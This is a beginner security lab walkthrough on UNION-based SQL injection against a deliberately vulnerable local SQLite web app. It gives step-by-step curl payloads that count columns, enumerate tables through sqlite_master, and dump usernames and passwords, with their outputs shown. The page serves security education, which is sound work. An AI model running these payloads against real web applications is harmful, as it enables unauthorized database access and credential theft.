# Union-Based SQL Injection

| | |
|---|---|
| Type | Guided Lab |
| Level | Beginner |
| Time | 20 min |
| Access | Free |
| Content here | Full |
| In courses | none (skill tree only) |
| Skills | Web Application Risks, Input Validation, Asset Identification, Security Reporting, Output Redirection, File Viewing |
| Lab page | [https://labex.io/labs/linux-union-based-sql-injection-656157](https://labex.io/labs/linux-union-based-sql-injection-656157) |

> In this lab, you will go deeper into database exploitation by utilizing UNION-based SQL Injection. You will manually determine the database schema's column count, discover internal table names, and construct complex queries to extract sensitive user credentials directly to the webpage.

## Steps

1. Introduction
2. Determine Column Count (ORDER BY) *(checked)*
3. Find Usable Columns (UNION SELECT) *(checked)*
4. Discover Database Tables *(checked)*
5. Extract User Credentials *(checked)*
6. Summary

---

## 1. Introduction

In this lab, you will go deeper into database exploitation by utilizing UNION-based SQL Injection. A UNION-based attack allows an attacker to extract data from other tables in the database by appending a `UNION SELECT` statement to the original vulnerable query.

Union-based SQLi is powerful because it turns a read-only page into a place where attacker-chosen query results can be rendered. Instead of only changing logic, you are now reusing the application's own output channel to exfiltrate data.

To successfully perform a UNION-based SQL injection, two key requirements must be met. First, the injected query must return the same number of columns as the original query. Second, the data types of the corresponding columns must be compatible.

You will manually determine the database schema's column count, discover internal table names, and construct complex queries to extract sensitive user credentials directly to the webpage.

## 2. Determine Column Count (ORDER BY)

In this step, you will learn how to determine the number of columns returned by the original database query. This is the crucial first step because a `UNION` statement will fail if the two queries do not have the exact same number of columns.

A common technique to find the column count is using the `ORDER BY` clause. The `ORDER BY` clause tells the database to sort the results by a specific column number. If you ask the database to sort by a column number that does not exist, it will throw an error. By incrementing the number until an error occurs, you can figure out exactly how many columns are present.

This step is really about aligning your injected query with the shape of the original one. `UNION` only works when the database sees both result sets as structurally compatible.

A vulnerable web application is currently running on your local machine at port `8080`. We will use the `curl` command-line tool to interact with it. Note that we use the `+` character in the URL to represent spaces, which is standard URL encoding.

First, let's test if the application works normally by querying product ID 1:

```bash
curl "http://localhost:8080/?id=1"
```

You should see HTML output displaying a Laptop. Now, let's start injecting the `ORDER BY` clause. We will start by ordering by the first column:

```bash
curl "http://localhost:8080/?id=1+ORDER+BY+1"
```

The page loads normally, which means there is at least 1 column. Let's try ordering by 2 columns:

```bash
curl "http://localhost:8080/?id=1+ORDER+BY+2"
```

The page still loads normally. Let's try 3 columns:

```bash
curl "http://localhost:8080/?id=1+ORDER+BY+3"
```

Still successful. Now, let's try ordering by 4 columns:

```bash
curl "http://localhost:8080/?id=1+ORDER+BY+4"
```

```plaintext
...
<tr><td>Error</td><td>1st ORDER BY term out of range - should be between 1 and 3</td><td></td></tr>
...
```

This time, the application returns an error message stating that the term is out of range. Because `ORDER BY 3` worked but `ORDER BY 4` failed, we now know with absolute certainty that the original query returns exactly **3 columns**.

*This step is checked by the lab.*

## 3. Find Usable Columns (UNION SELECT)

In this step, you will use the `UNION SELECT` statement to determine which of the 3 columns are actually displayed on the webpage. Sometimes a query selects multiple columns, but the application only renders a few of them in the HTML.

Displayed columns matter because only visible output channels help you exfiltrate useful data to the page. A successful injection is not automatically a useful one unless the results show up somewhere you can observe.

To see our injected data clearly, we want to make the original query return an empty result. We can do this by providing an invalid product ID, such as `-1`. Since there is no product with an ID of `-1`, the original query returns nothing, and only the results of our `UNION SELECT` will be displayed.

Since we discovered there are 3 columns in the previous step, we will inject `UNION SELECT 1,2,3`.

Execute the following command in your terminal:

```bash
curl "http://localhost:8080/?id=-1+UNION+SELECT+1,2,3"
```

Look closely at the HTML table in the output:

```plaintext
...
<table border="1">
    <tr><th>ID</th><th>Name</th><th>Description</th></tr>

    <tr><td>1</td><td>2</td><td>3</td></tr>

</table>
...
```

You can see the numbers `1`, `2`, and `3` printed inside the table cells. This indicates that all three columns are vulnerable and can be used to display text extracted from the database. We can replace these numbers with actual database queries to extract sensitive information.

*This step is checked by the lab.*

## 4. Discover Database Tables

In this step, you will extract the names of the tables hidden inside the database.

Different database management systems store their schema information in different places. For example, MySQL uses `information_schema.tables`. The application we are attacking uses SQLite. In SQLite, the master table that holds all database schema information is called `sqlite_master`.

We can query the `sqlite_master` table to find the names of all other tables. The `sqlite_master` table has a column called `name` which stores the table names, and a column called `type` which specifies the object type.

We will replace the number `2` in our previous `UNION SELECT` payload with the `name` column from `sqlite_master`.

Execute the following command to discover the tables:

```bash
curl "http://localhost:8080/?id=-1+UNION+SELECT+1,name,3+FROM+sqlite_master+WHERE+type='table'"
```

Review the output:

```plaintext
...
<table border="1">
    <tr><th>ID</th><th>Name</th><th>Description</th></tr>

    <tr><td>1</td><td>products</td><td>3</td></tr>

    <tr><td>1</td><td>users</td><td>3</td></tr>

</table>
...
```

The output reveals two tables in the database: `users` and `products`. The `products` table is what the application normally queries, but the `users` table is highly interesting to us as an attacker, as it likely contains account credentials.

*This step is checked by the lab.*

## 5. Extract User Credentials

In this final step, you will extract the sensitive data from the `users` table you discovered.

Typically, a `users` table contains columns like `username` and `password`. We can guess these column names, or we could have extracted the exact table creation SQL from the `sqlite_master` table. For this lab, we will assume the columns are named `username` and `password`.

We will construct a final `UNION SELECT` payload to extract the `username` into the second column of the webpage, and the `password` into the third column. We will also save the output to a file named `credentials.txt` in our project directory so we can easily review it.

Execute the following command to extract the credentials and save them to a file:

```bash
curl "http://localhost:8080/?id=-1+UNION+SELECT+1,username,password+FROM+users" > /home/labex/project/credentials.txt
```

Now, let's read the contents of the file you just created to see the stolen credentials:

```bash
cat /home/labex/project/credentials.txt
```

Look at the HTML table in the saved output:

```plaintext
...
<table border="1">
    <tr><th>ID</th><th>Name</th><th>Description</th></tr>

    <tr><td>1</td><td>admin</td><td>supersecret_admin_pass</td></tr>

    <tr><td>1</td><td>john</td><td>john_password123</td></tr>

</table>
...
```

Congratulations! You have successfully exploited a Union-Based SQL Injection vulnerability to extract the administrator's password (`supersecret_admin_pass`) and another user's credentials directly from the database.

*This step is checked by the lab.*

## 6. Summary

In this lab, you successfully executed a Union-Based SQL Injection attack against a vulnerable web application. You learned how to systematically exploit the database by using the `ORDER BY` clause to determine the exact number of columns returned by the original query. Next, you used `UNION SELECT` with placeholder numbers to identify which columns are reflected on the webpage. Then, you queried the internal `sqlite_master` table to enumerate the hidden database schema and discover the `users` table. Finally, you constructed a payload to extract sensitive usernames and plaintext passwords directly into the application's HTML response.

This exercise demonstrates the severe impact of SQL injection vulnerabilities. To prevent these attacks, developers must always use parameterized queries (prepared statements) instead of dynamically concatenating user input into SQL strings.

